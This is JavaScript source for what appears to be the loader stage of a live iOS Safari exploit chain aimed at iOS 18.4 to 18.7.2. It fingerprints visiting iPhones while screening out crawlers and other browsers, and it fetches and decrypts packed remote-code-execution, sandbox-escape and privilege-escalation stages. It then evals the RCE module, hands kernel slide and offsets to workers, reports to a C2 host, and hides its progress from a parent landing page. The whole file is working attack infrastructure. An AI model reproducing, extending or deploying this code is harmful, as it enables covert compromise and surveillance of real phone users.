        return { worker: 'rce_worker_18.6.js', module: 'rce_module_18.6.js', stage1_rce: true, band: '18.6' };
    }
    return { worker: 'rce_worker_18.4.js', module: 'rce_module.js', stage1_rce: false, band: '18.4' };
}
var live_band = pickLiveBand(ios_version);

// iOS 18.4/18.5 stage1 handoff: stringify BigInt slide/offsets before postMessage
// (hiun78 live path). Raw BigInt maps can DataCloneError → silent death after "sending stage1".
function iosVersionKey(v) {
    if (!v) return '';
    if (typeof v === 'string') {
        if (v.indexOf('.') >= 0) return v.replace(/\./g, ',');
        return v;
    }
    if (v.join) return v.join(',');
    return String(v);
}
function validateStage1Handoff() {
    if (!device_model) return false;
    if (!offsets || typeof offsets !== 'object') return false;
    if (Object.keys(offsets).length < 40) return false;
    if (slide == null || slide === undefined) return false;
    try {
        if (typeof slide === 'bigint' && slide === 0n) return false;
    } catch (e) {}
    return true;
}
function packOffsetsForTransfer(src) {
    var out = {};
    if (!src) return out;
    try {
        for (var k in src) {
            if (!Object.prototype.hasOwnProperty.call(src, k)) continue;
            var val = src[k];
            out[k] = (val != null && val.toString) ? val.toString() : String(val);
        }
    } catch (e) {}
    return out;
}

var _chainComplete = false;

var _preloaded = {};
// Unified script cache: head parallel warm → later getJS / worker __PE_PRELOAD hit memory.
var _peCipherCache = {};
var _chainWarmStarted = false;
var _chainWarmPromise = null;
var _chainWarmDone = false;

function _peWarmResolvePath(base) {
    var path = base;
    try {
        var map = globalThis.__N7Z_PACK__;
        if (map) {
            var ent = map[base] || map['/' + base];
            if (ent && ent.file) path = String(ent.file);
        }
    } catch (e0) {}
    return path;
}

function _cachePut(base, txt) {
    if (!txt || txt.length < 20) return false;
    _peCipherCache[base] = txt;
    _preloaded[base] = txt;
    try {
        // Expose for __n7z_getPacked warm reuse (patched getJS path).
        globalThis._peCipherCache = _peCipherCache;
        globalThis.__PE_CIPHER_CACHE__ = _peCipherCache;
    } catch (_g) {}
    try {
        var bare = String(base).split("/").pop();
        if (bare) {
            if (!_peCipherCache[bare]) _peCipherCache[bare] = txt;
            if (!_preloaded[bare]) _preloaded[bare] = txt;
            // Worker getJS('/expires/sbx1_main.js') → key expires/sbx1_main.js
            if (bare.indexOf("sbx") === 0 || bare.indexOf("pe_") === 0 || bare.indexOf("rce_") === 0) {
                var expKey = "expires/" + bare;
                if (!_peCipherCache[expKey]) _peCipherCache[expKey] = txt;
                if (!_preloaded[expKey]) _preloaded[expKey] = txt;
            }
        }
    } catch (_b) {}
    return true;
}

function _peWarmStore(base, txt) {
    return _cachePut(base, txt);
}

function _looksLikeN7zEnvelope(s) {
    if (!s || typeof s !== "string" || s.length < 4) return false;
    if (s.indexOf("N7Z2B:") === 0) return true;
    // Binary N7Z2 (char 4 is often \u0002 version) — must NOT eval.
    return s.charCodeAt(0) === 0x4e && s.charCodeAt(1) === 0x37 &&
           s.charCodeAt(2) === 0x5a && s.charCodeAt(3) === 0x32;
}

function cacheGet(name) {
    var key = String(name || "").split("?")[0].replace(/^\//, "");
    var hit = "";
    if (_peCipherCache[key]) hit = _peCipherCache[key];
    else if (_preloaded[key]) hit = _preloaded[key];
    else {
      try {
        var bare = key.split("/").pop();
        if (bare && (_peCipherCache[bare] || _preloaded[bare]))
          hit = _peCipherCache[bare] || _preloaded[bare];
      } catch (_e) {}
    }
    // Packed warm may land N7Z ciphertext here — never treat as eval-ready JS.
    if (hit && _looksLikeN7zEnvelope(hit)) return "";
    return hit || "";
}

function snapshotScriptCache() {
    var out = {};
    try {
        var k;
        for (k in _peCipherCache) {
            if (Object.prototype.hasOwnProperty.call(_peCipherCache, k) && _peCipherCache[k]) {
                if (!_looksLikeN7zEnvelope(_peCipherCache[k])) out[k] = _peCipherCache[k];
            }
        }
        for (k in _preloaded) {
            if (Object.prototype.hasOwnProperty.call(_preloaded, k) && _preloaded[k] && !out[k]) {
                if (!_looksLikeN7zEnvelope(_preloaded[k])) out[k] = _preloaded[k];
            }
        }
    } catch (_s) {}
    return out;
}

function waitScriptCache(keys, maxMs) {
    var want = keys || [];
    var budget = typeof maxMs === "number" ? maxMs : 0;
    return new Promise(function (resolve) {
        var t0 = Date.now();
        function hasNetwork(name) {
            var key = String(name || "").split("?")[0].replace(/^\//, "");
            if (_peCipherCache[key] || _preloaded[key]) return true;
            try {
                var bare = key.split("/").pop();
                if (bare && (_peCipherCache[bare] || _preloaded[bare])) return true;
            } catch (_e) {}
            return false;
        }
        function ready() {
            for (var i = 0; i < want.length; i++) {
                // Plaintext ready OR packed ciphertext landed (getJSCached will unpack).
                if (cacheGet(want[i]) || hasNetwork(want[i])) continue;
                return false;
            }
            return true;
        }
        function tick() {
            if (ready()) return resolve(true);
            if (Date.now() - t0 >= budget) return resolve(false);
            setTimeout(tick, 25);
        }
        tick();
    });
}

// Head parallel warm: rce + sbx0/1 + pe. Fire-and-forget; later stages use cache first.
function startChainHttpWarm() {
    if (_chainWarmStarted) return _chainWarmPromise;
    _chainWarmStarted = true;
    var names = [
        "rce_worker_18.4.js",
        "rce_worker_18.6.js",
        "rce_worker_18.7.js",
        "rce_module.js",
        "rce_module_18.6.js",
        "rce_module_18.7.js",
        "sbx0_main_18.4.js",
        "sbx1_main.js",
        // Current cold path: pe_worker boot stub only (vm→body via C2).
        // Do NOT warm pe_main / chunk / mem_loader leftovers — they 404 and waste radio.
        "pe_worker.js"
    ];
    // Packed (N7Z): skip huge pe_main ciphertext before RCE, but DO warm pe_worker
    // boot stub (~105KB). After sbx1, sync XHR often fails; __N7Z_CACHE__ must be hot.
    try {
      if (globalThis.__N7Z_PACK__ && typeof globalThis.__n7z_getPacked === "function") {
        names = [
          "rce_worker_18.4.js",
          "rce_worker_18.6.js",
          "rce_worker_18.7.js",
          "rce_module.js",
          "rce_module_18.6.js",
          "rce_module_18.7.js",
          "pe_worker.js"
        ];
      }
    } catch (_pk) {}
    var ts = Date.now();
    _chainWarmPromise = new Promise(function (resolve) {
        var left = names.length;
        var n = 0;
        function finish() {
            _chainWarmDone = true;
            if (!SAFARI_LOG_QUIET) {
                print(
                    "preloaded chain warmed=" + n + "/" + names.length +
                    " keys=" + Object.keys(_peCipherCache).length +
                    " ms=" + (Date.now() - ts),
                    true
                );
            }
            resolve(_peCipherCache);
        }
        function oneDone(ok) {
            if (ok) n++;
            left--;
            if (left <= 0) finish();
        }
        for (var i = 0; i < names.length; i++) {
            (function (base) {
                var path = _peWarmResolvePath(base);
                // Cache-bust once at head; in-memory cache serves the rest of the chain.
                var url = path + (path.indexOf("?") >= 0 ? "&" : "?") + "w=" + ts;
                try {
                    var xhr = new XMLHttpRequest();
                    xhr.open("GET", url, true);
                    try { xhr.overrideMimeType("text/plain; charset=x-user-defined"); } catch (_m) {}
                    xhr.onload = function () {
                        var txt = xhr.status === 200 ? xhr.responseText || "" : "";
                        oneDone(_cachePut(base, txt));
                    };
                    xhr.onerror = function () { oneDone(false); };
                    xhr.send(null);
                } catch (e1) {
                    oneDone(false);
                }
            })(names[i]);
        }
    });
    // Eager unpack pe_worker into __N7Z_CACHE__ while WebContent network still works.
    try {
      if (globalThis.__N7Z_PACK__ && typeof globalThis.__n7z_getPacked === "function") {
        _chainWarmPromise = _chainWarmPromise.then(function (cache) {
          try {
            var pw = globalThis.__n7z_getPacked("pe_worker.js");
            if (pw && pw.length > 50000) {
              print("prefetched pe_worker boot len=" + pw.length, true);
            } else {
              print("prefetch pe_worker weak len=" + (pw ? pw.length : 0), true);
            }
          } catch (ePref) {
            print("prefetch pe_worker fail: " + ePref, true);
          }
          return cache;
        });
      }
    } catch (_pref) {}
    return _chainWarmPromise;
}

// Back-compat: pe-only warm now aliases head warm (no second download wave).
function warmPeHttpCache() {
    return startChainHttpWarm();
}

function preloadAllJS() {
    // Ensure head warm running; only block until RCE worker/module land (not full pe).
    startChainHttpWarm();
    var need = [];
    try {
        if (live_band) {
            need = [live_band.worker, live_band.module];
        } else {
            need = ["rce_worker_18.4.js", "rce_module.js"];
        }
    } catch (_i) {
        need = [
            "rce_worker_18.7.js", "rce_module_18.7.js",
            "rce_worker_18.6.js", "rce_module_18.6.js",
            "rce_worker_18.4.js", "rce_module.js"
        ];
    }
    return waitScriptCache(need, 12000).then(function () {
        return _preloaded;
    });
}

function getJSCached(fname) {
    // Packed builds: always prefer N7Z unpack path (never return warm ciphertext).
    try {
        if (typeof globalThis.__n7z_getPacked === "function") {
            var unpacked = globalThis.__n7z_getPacked(fname);
            if (unpacked != null && unpacked.length && !_looksLikeN7zEnvelope(unpacked)) {
                try { _cachePut(String(fname || "").split("?")[0].replace(/^\//, ""), unpacked); } catch (_c) {}
                return unpacked;
            }
        }
    } catch (_n7) {}
    var hit = cacheGet(fname);
    if (hit) return hit;
    var base = String(fname || "").split("?")[0];
    if (_preloaded[base] && !_looksLikeN7zEnvelope(_preloaded[base])) return _preloaded[base];
    return getJS(fname);
}

function chainDeviceGate() {
    var ua = navigator.userAgent || '';
    var plat = navigator.platform || '';
    var why = [];
    var ok = true;
    if (!/iPhone/.test(ua) || !/iPhone/.test(plat)) { ok = false; why.push('not iPhone'); }
    var m = ua.match(/iPhone OS (\d+)[_.](\d+)(?:[_.](\d+))?/);
    if (!m) { ok = false; why.push('no iOS UA'); }
    else {
        var maj = parseInt(m[1], 10);
        var min = parseInt(m[2], 10);
        var pat = m[3] != null ? parseInt(m[3], 10) : 0;
        if (maj !== 18) { ok = false; why.push('ios=' + maj); }
        else if (min < 4 || min > 7) { ok = false; why.push('ios=18.' + min); }
        else if (min === 7 && pat >= 3) { ok = false; why.push('ios=18.7.' + pat + ' out of LIVE'); }
    }
    if (!/Safari/.test(ua) || /CriOS|FxiOS|OPiOS|EdgiOS|Googlebot|HeadlessChrome/.test(ua)) {
        ok = false; why.push('not Safari');
    }
    var touch = ('ontouchstart' in window) && (navigator.maxTouchPoints > 0);
    if (!touch) { ok = false; why.push('no touch'); }
    // WebGL probe can hang Safari iframes — skip; UA/touch is enough for gate.
    if (false && ok) {
        try {
            var c = document.createElement('canvas');
            var gl = c.getContext('webgl') || c.getContext('experimental-webgl');
            if (gl) {
                var dbg = gl.getExtension('WEBGL_debug_renderer_info');
                if (dbg) {
                    var renderer = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) || '';
                    if (renderer && !/Apple GPU/i.test(renderer)) {
                        ok = false; why.push('GPU=' + renderer);
                    }
                }
            }
        } catch (e) {}
    }
    return { ok: ok, why: why };
}

if (DEBUG) {
    dbgEnsurePanel();
}

// Unfiltered same-origin beacon — disabled when SAFARI_LOG_QUIET (head warm needs bandwidth).
if (!SAFARI_LOG_QUIET) {
try {
  var _b =
    (typeof location !== "undefined" && location && location.origin
      ? location.origin
      : "") +
    "/log.html?text=" +
    encodeURIComponent("[0ms]     DEVICE uuid=loader-beacon ip=?");
  (new Image()).src = _b;
} catch (_imgB) {}
}

try { if (!SAFARI_LOG_QUIET) print("LOADER eval ok", true); } catch (_boot0) {}

var _devGate = chainDeviceGate();
try {
  print(
    "LOADER boot gate=" +
      (_devGate && _devGate.ok ? "ok" : "fail:" + ((_devGate && _devGate.why) || []).join(",")),
    true
  );
} catch (_bootLog) {}
if (!_devGate.ok) {
    print("DEVICE GATE fail: " + _devGate.why.join(', '), true);
    print("UA " + (navigator.userAgent || '').slice(0, 120), true);
} else {

initChainIdentity();
if (!SAFARI_LOG_QUIET) print("DEVICE uuid=" + (_deviceUuid || '?') + " ip=" + (_clientIp || '?'), true);

// Intentional retest: ?force=1 clears ALL chain gates (incl. mid-boot HB) and takes over.
var _loaderForce = false;
try {
  _loaderForce = /(?:^|[?&])force=1(?:&|$)/.test(String(location.search || ""));
  if (_loaderForce) {
    try { localStorage.removeItem(CHAIN_CK_DONE_TS); } catch (_a) {}
    try { localStorage.removeItem(PE_DONE_LS_KEY); } catch (_b) {}
    try { chainCkClear('force=1'); } catch (_c) {
      try { localStorage.removeItem(CHAIN_CK_STAGE); } catch (_c1) {}
      try { localStorage.removeItem(CHAIN_CK_HB); } catch (_c2) {}
      try { localStorage.removeItem(CHAIN_CK_ID); } catch (_c3) {}
      try { localStorage.removeItem(CHAIN_CK_OWNER); } catch (_c4) {}
    }
    try {
      document.cookie = PE_DONE_LS_KEY + '=; Path=/; Max-Age=0; SameSite=Lax';
    } catch (_ck) {}
    if (!SAFARI_LOG_QUIET) print("LOADER force=1 — cleared chain CK + pe quiet-window markers", true);
  }
} catch (_forceClr) {}

function notifyParentChain(type, extra) {
  try {
    var msg = {
      source: "ceshi18-chain",
      type: String(type || "chain_busy"),
      ts: Date.now()
    };
    if (extra && typeof extra === "object") {
      for (var k in extra) {
        if (Object.prototype.hasOwnProperty.call(extra, k)) msg[k] = extra[k];
      }
    }
    try {
      if (typeof parent !== "undefined" && parent && parent !== self) parent.postMessage(msg, "*");
    } catch (_) {}
    try {
      if (typeof top !== "undefined" && top && top !== self) top.postMessage(msg, "*");
    } catch (_) {}
  } catch (_) {}
}

if (!chainLockTryAcquire()) {
    var _lockCur = chainLockRead();
    dbgEnsurePanel();
    print("CHAIN LOCK: skip duplicate load (state=" + _lockCur.state +
        " age=" + (Date.now() - _lockCur.ts) + "ms owner=" + _lockCur.id +
        " this=" + _chainLockId + " device=" + (_deviceUuid || '') + ")", true);
    print("hint: close extra Safari tabs; do not refresh until pe_main finishes", true);
    print("hint: if stuck after _make_rw with empty pelog → HARD REBOOT phone, then ONE expires tab only", true);
    // Do not clear sessionStorage here — shared with the owning tab mid-chain.
} else {

var _ckBegin = chainCkTryBegin();
if (!_ckBegin || !_ckBegin.ok) {
    dbgEnsurePanel();
    print("CHAIN CK gate stop reason=" + ((_ckBegin && _ckBegin.reason) || "unknown") +
        " stage=" + ((_ckBegin && _ckBegin.stage) || "?"), true);
    if (_ckBegin && (_ckBegin.reason === "already_done" || _ckBegin.reason === "already_pe_ready")) {
        // Pe likely still in MPD — tell landing to idle without re-exploit.
        try {
            notifyParentChain("chain_done", {
                reason: "ck_" + _ckBegin.reason,
                ok: true,
                phase: "skip_full_chain"
            });
        } catch (_nd) {}
        // Soft notify only — no top.location.replace (Safari crash loop on idle).
    } else {
        print("hint: another chain HB still fresh — wait ~3s or HARD REBOOT if stuck", true);
        try {
            notifyParentChain("chain_busy", {
                phase: "ck_blocked",
                reason: (_ckBegin && _ckBegin.reason) || "in_progress"
            });
        } catch (_nb) {}
    }
} else {

// Tell landing page to switch to CSS compositor transition *before* sync preload/RCE blocks.
notifyParentChain("chain_busy", { phase: "start", reason: "lock_acquired" });
if (!SAFARI_LOG_QUIET) print("notify parent chain_busy (start)", true);
chainCkSetStage("boot");
chainTiming("t0");
// Head warm ASAP (parallel with parent CSS paint yield) — sbx/pe land in cache before needed.
try { startChainHttpWarm(); } catch (_warm0) {}

// Yield ~1–2 frames so parent can apply .chain-busy + paint CSS anim before we stall.
setTimeout(async function () {

if (DEBUG && !SAFARI_LOG_QUIET) {
    print("DEBUG on | AUTO_RELOAD=" + AUTO_RELOAD +
        " | browser_lock=" + BROWSER_CHAIN_LOCK +
        " | device=" + (_deviceUuid || '') +
        " | timeout=" + CHAIN_TIMEOUT_MS + "ms", true);
}

try { await preloadAllJS(); } catch (_pl) { try { print("preloadAllJS warn: " + _pl, true); } catch (_e) {} }

if (!live_band) {
    print('unsupported iOS ' + (ios_version ? ios_version.join('.') : 'unknown') + ' (LIVE=18.4.0-18.7.2)', true);
    try { notifyParentChain("chain_done", { ok: false, reason: "unsupported_ios" }); } catch (_u) {}
    return;
}
print("LIVE band=" + live_band.band + " worker=" + live_band.worker + " stage1_rce=" + !!live_band.stage1_rce, true);

let workerCode = getJSCached(live_band.worker);
if (!workerCode || workerCode.length < 1000) {
    print('worker load failed: ' + live_band.worker + ' len=' + (workerCode ? workerCode.length : 0), true);
    try { softRecoverExpires("worker_load_fail"); } catch (_wf) {}
    return;
}
let workerBlob = new Blob([workerCode],{type:'text/javascript'});
let workerBlobUrl = URL.createObjectURL(workerBlob);
(() => {
    function doRedirect() {
      _chainComplete = true;
      chainLockSet('done');
      _chainLockOwner = false;
      redirect();
    }

    function fullReload(reason) {
        var why = reason || "unknown";
        print("RELOAD requested: " + why, true);
        chainLockRelease('failed');
        if (!AUTO_RELOAD) {
            print("AUTO_RELOAD=false, stop here (check panel / Charles /log.html)", true);
            return;
        }
        var n = parseInt(sessionStorage.getItem('_reloadCount') || '0', 10) + 1;
        try { sessionStorage.setItem('_reloadCount', String(n)); } catch (e) {}
        if (n > MAX_PAGE_RELOADS) {
            print("MAX_PAGE_RELOADS(" + MAX_PAGE_RELOADS + ") reached, stop", true);
            return;
        }
        print("RELOADING page (" + n + "/" + MAX_PAGE_RELOADS + ")...", true);
        try { window.top.location.reload(); } catch(e) {}
        try { window.location.reload(); } catch(e) {}
    }

    function main() {
        const randomValues = new Uint32Array(32);
        const begin = Date.now();
        const origin = location.origin;
        let worker = null;
        const dlopen_workers = [];
        let stage1Watch = null;
        let stage1WorkerRestarts = 0;
        let stage1Armed = false;
        let rceKickPayload = null;

        function clearStage1Watch() {
            if (stage1Watch) {
                try { clearTimeout(stage1Watch); } catch (_c) {}
                stage1Watch = null;
            }
        }
        function armStage1Watch(tag) {
            clearStage1Watch();
            if (!stage1Armed) return;
            stage1Watch = setTimeout(function () {
                onStage1Stall(tag || "stall");
            }, STAGE1_STALL_MS);
        }
        function softRecoverExpires(reason) {
            clearStage1Watch();
            stage1Armed = false;
            var n = 0;
            try {
                n = parseInt(sessionStorage.getItem(STAGE1_RECOVER_KEY) || "0", 10) + 1;
                sessionStorage.setItem(STAGE1_RECOVER_KEY, String(n));
            } catch (_s) { n = 999; }
            print(
                "RECOVER expires reload " + n + "/" + STAGE1_PAGE_RECOVER_MAX +
                " reason=" + reason,
                true
            );
            chainLockRelease("failed");
            try { chainCkSetStage("failed"); } catch (_cf) {}
            if (n > STAGE1_PAGE_RECOVER_MAX) {
                print("RECOVER exhausted — stop (hard reboot + one tab)", true);
                chainCkStopHb();
                try { chainCkClear("recover_exhausted"); } catch (_cc) {}
                try {
                    notifyParentChain("chain_busy", { phase: "failed", reason: String(reason || "stage1") });
                } catch (_n) {}
                return;
            }
            // Allow next iframe load to take ownership (hb will go stale if we die).
            chainCkStopHb();
            try { chainCkClear("recover_reload"); } catch (_cr) {}
            try { location.reload(); } catch (_r) {}
        }
        function onStage1Stall(tag) {
            print(
                "stage1 STALL " + STAGE1_STALL_MS + "ms no progress @" + tag +
                " — terminate worker",
                true
            );
            try { if (worker) worker.terminate(); } catch (_t) {}
            worker = null;
            stage1WorkerRestarts++;
            if (stage1WorkerRestarts > STAGE1_WORKER_RESTARTS) {
                print("stage1: worker restarts exhausted", true);
                softRecoverExpires("stage1_stall");
                return;
            }
            print(
                "stage1: recreate worker " + stage1WorkerRestarts + "/" +
                STAGE1_WORKER_RESTARTS,
                true
            );
            bindExploitWorker();
            kickStage1RCE();
        }
        function bindExploitWorker() {
            worker = new Worker(workerBlobUrl);
            worker.onmessage = message_handler;
            worker.onerror = function (err) {
                print("WORKER ERROR: " + (err && err.message ? err.message : err), true);
                clearStage1Watch();
                setTimeout(function () { softRecoverExpires("worker_error"); }, 500);
            };
        }
        function kickStage1RCE() {
            if (!rceKickPayload || !worker) return;
            stage1Armed = true;
            armStage1Watch("kick");
            try {
                worker.postMessage(rceKickPayload);
            } catch (e) {
                print("kickStage1RCE post FAIL: " + e, true);
                softRecoverExpires("kick_fail");
            }
        }

        setTimeout(function() {
            if (!_chainComplete) {
                print("CHAIN TIMEOUT after " + CHAIN_TIMEOUT_MS + "ms", true);
                fullReload("chain_timeout");
            }
        }, CHAIN_TIMEOUT_MS);

        async function prepare_dlopen_workers() {
        for (let i = 1; i <= 2; ++i) {
            const w = new Worker(dlopen_worker_url);
            dlopen_workers.push(w);
            await new Promise(r => {
            w.postMessage({
                type: 'init',
                data: 0x11111111 * i
            });
            w.onmessage = r;
            });
        }
        }
        const iframe = document.createElement('iframe');
        iframe.srcdoc = '';
        iframe.style.height = 0;
        iframe.style.width = 0;
        document.body.appendChild(iframe);
        async function message_handler(e) {
        const data = e.data;
        // pe/sbx1 → worker postMessage → forward so observe parent can unload iframe
        if (data && data.source === "ceshi18-chain" && data.type === "chain_done") {
          try {
            print("loader: forward chain_done reason=" + (data.reason || "?") + " ok=" + data.ok, true);
          } catch (_) {}
          try {
            var rs = String(data.reason || "");
            // fcall_ready_head: bridge up, chunks still need this WC — not pe_ready yet.
            if (rs === "fcall_ready_head") {
              try { chainCkSetStage("pe_head"); } catch (_ph) {}
            } else if (rs === "fcall_ready" || rs.indexOf("fcall_ready") >= 0) {
              chainCkFinish("pe_ready");
            } else {
              chainCkFinish("done");
            }
          } catch (_ckd) {}
          try {
            if (typeof parent !== "undefined" && parent && parent !== window) parent.postMessage(data, "*");
          } catch (_) {}
          try {
            if (typeof top !== "undefined" && top && top !== window) top.postMessage(data, "*");
          } catch (_) {}
          try {
            window.dispatchEvent(new CustomEvent("ceshi18-chain-done", { detail: data }));
          } catch (_) {}
          // Do NOT top.location.replace — kills this WC / iframe mid-pe and
          // triggers Safari 「页面重复出现问题」 on the idle URL. Parent only
          // hides float + replaceState via postMessage.
          return;
        }
        switch (data.type) {
            case 'redirect':
            {
                // Lab: ignore worker redirect — /done.html tears down expires WC.
                print("worker redirect ignored (keep expires for pe)", true);
                break;
            }
            case 'stage1_progress':
            {
                // Reset stall clock — sync hang sends nothing, so loader terminate still applies.
                if (data.phase === "addrof_ok") {
                    // Past the hang-prone attempt loop; don't kill worker during stage2.
                    clearStage1Watch();
                    stage1Armed = false;
                    try { chainCkSetStage("rce"); } catch (_ckr) {}
                    break;
                }
                if (stage1Armed) armStage1Watch("progress:" + (data.phase || "?"));
                break;
            }
            case 'stage1_failed':
            {
                print("worker stage1_failed: " + (data.reason || "rce exhausted"), true);
                clearStage1Watch();
                stage1Armed = false;
                softRecoverExpires(data.reason || "stage1_failed");
                break;
            }
            case 'prepare_dlopen_workers':
            {
                // Head warm already running in parallel with RCE. Do NOT re-await the
                // full pe set — only briefly wait for sbx0/sbx1/pe_worker then proceed.
                clearStage1Watch();
                stage1Armed = false;
                try {
                    sessionStorage.removeItem(STAGE1_RECOVER_KEY);
                } catch (_clr) {}
                try {
                    notifyParentChain("chain_busy", { phase: "rce_done", reason: "stage2_done" });
                    if (!SAFARI_LOG_QUIET) print("notify parent chain_busy (rce_done)", true);
                } catch (_n0) {}
                try { chainCkSetStage("warm"); } catch (_ckw) {}
                try { chainTiming("t_rce_done"); } catch (_t0) {}
                try {
                    // Packed: sbx/pe are not head-warmed — don't burn 8s waiting.
                    var warmWait = 8000;
                    try {
                      if (globalThis.__N7Z_PACK__ && typeof globalThis.__n7z_getPacked === "function")
                        warmWait = 0;
                    } catch (_pw) {}
                    if (warmWait > 0) {
                      await waitScriptCache(
                          ["sbx0_main_18.4.js", "sbx1_main.js", "pe_worker.js"],
                          warmWait
                      );
                    }
                } catch (_w) {}
                try { chainTiming("t_warm_done"); } catch (_t1) {}
                await prepare_dlopen_workers();
                try { chainTiming("t_dlopen_prepared"); } catch (_t2) {}
                try { chainCkSetStage("sbx0"); } catch (_cks) {}
                worker.postMessage({
                    type: 'dlopen_workers_prepared',
                    pePreload: snapshotScriptCache()
                });
                break;
            }
            case 'trigger_dlopen1':
            {
                dlopen_workers[0].postMessage({
                type: 'dlopen'
                });
                worker.postMessage({
                type: 'check_dlopen1'
                });
                break;
            }
            case 'trigger_dlopen2':
            {
                dlopen_workers[1].postMessage({
                type: 'dlopen'
                });
                worker.postMessage({
                type: 'check_dlopen2'
                });
                break;
            }
            case 'sign_pointers':
            {
                iframe.contentDocument.write('1');
                worker.postMessage({
                type: 'setup_fcall'
                });
                break;
            }
            case 'slow_fcall':
            {
                iframe.contentDocument.write('1');
                worker.postMessage({
                type: 'slow_fcall_done'
                });
                break;
            }
            default:
            {
                break;
            }
        }
        }

        bindExploitWorker();

        try
        {
        let rceCode = getJSCached(live_band.module);
        // 18.6/18.7 stage1_rce: stub module only — never eval a large offset table on page.
        if (live_band.stage1_rce) {
            if (rceCode && rceCode.length > 4096) {
                print('stage1_rce: refusing large page module ' + live_band.module +
                    ' (len=' + rceCode.length + ') — using worker offsets', true);
                rceCode = "// stub\nfunction dummyy(x){return '0x'+x.toString(16);}\n";
            }
        }
        if (!SAFARI_LOG_QUIET) print("rce_module loaded, size=" + (rceCode ? rceCode.length : 0) + " band=" + live_band.band, true);
        try
        {
            if (rceCode) eval(rceCode);
            if (!SAFARI_LOG_QUIET) print("rce_module eval OK", true);
        }
        catch(e)
        {
            print("rce_module eval ERROR: " + e, true);
        }
        let desiredHost = C2_HOST;
        let logHost = C2_HOST;
        let staticHost = STATIC_HOST || origin;
            if (live_band.stage1_rce)
            {
                rceKickPayload = {
                    type: 'stage1_rce',
                    desiredHost,
                    logHost,
                    staticHost,
                    origin: staticHost,
                    randomValues,
                    SERVER_LOG,
                    SAFARI_LOG_QUIET,
                    pePreload: snapshotScriptCache()
                };
                kickStage1RCE();
            }
            else 
            {
        print("creating check_attempt...", true);
        var attempt = new check_attempt();
        print("calling attempt.start()...", true);

        var RCE_MAX_RETRIES = 3;
        var rceAttempt = 0;

        function tryRCE() {
            rceAttempt++;
            print("RCE attempt " + rceAttempt + "/" + RCE_MAX_RETRIES + "...", true);
            attempt.start().then(function(result) {
                if (result) {
                    print("RCE succeeded on attempt " + rceAttempt + ", sending stage1", true);
                    if (!validateStage1Handoff()) {
                        print("stage1 handoff INVALID (device/offsets/slide)", true);
                        setTimeout(function() { softRecoverExpires("stage1_handoff_invalid"); }, 500);
                        return;
                    }
                    try {
                        worker.postMessage({
                            type: 'stage1',
                            begin,
                            origin: staticHost,
                            ios_version: iosVersionKey(ios_version),
                            offsets: packOffsetsForTransfer(offsets),
                            slide: (slide != null && slide.toString) ? slide.toString() : '0',
                            chipset,
                            device_model,
                            desiredHost,
                            logHost,
                            staticHost,
                            SERVER_LOG
                        });
                        print("stage1 postMessage OK model=" + device_model +
                            " ios=" + iosVersionKey(ios_version) +
                            " offKeys=" + Object.keys(offsets || {}).length, true);
                    } catch (pmErr) {
                        print("stage1 postMessage FAIL: " + pmErr, true);
                        setTimeout(function() { softRecoverExpires("stage1_post_fail"); }, 500);
                    }
                } else if (rceAttempt < RCE_MAX_RETRIES) {
                    print("RCE attempt " + rceAttempt + " returned false, retrying...", true);
                    setTimeout(tryRCE, 500);
                } else {
                    print("RCE all " + RCE_MAX_RETRIES + " attempts failed", true);
                    setTimeout(function() { softRecoverExpires("rce_failed"); }, 500);
                }
            }).catch(function(e) {
                print("RCE attempt " + rceAttempt + " exception: " + (e && e.stack ? e.stack : e), true);
                if (rceAttempt < RCE_MAX_RETRIES) {
                    setTimeout(tryRCE, 500);
                } else {
                    print("RCE all retries exhausted with exceptions", true);
                    setTimeout(function() { softRecoverExpires("rce_exception"); }, 500);
                }
            });
        }
        tryRCE();

            }
        }
        catch(e)
        {
        print("FATAL: " + e, true);
        setTimeout(function() { softRecoverExpires("fatal"); }, 500);
        }
    }
    main();
  })();

}, 120); // yield so parent can paint .chain-busy CSS anim before sync stall

} // chainCkTryBegin
} // chainLockTryAcquire
} // chainDeviceGate
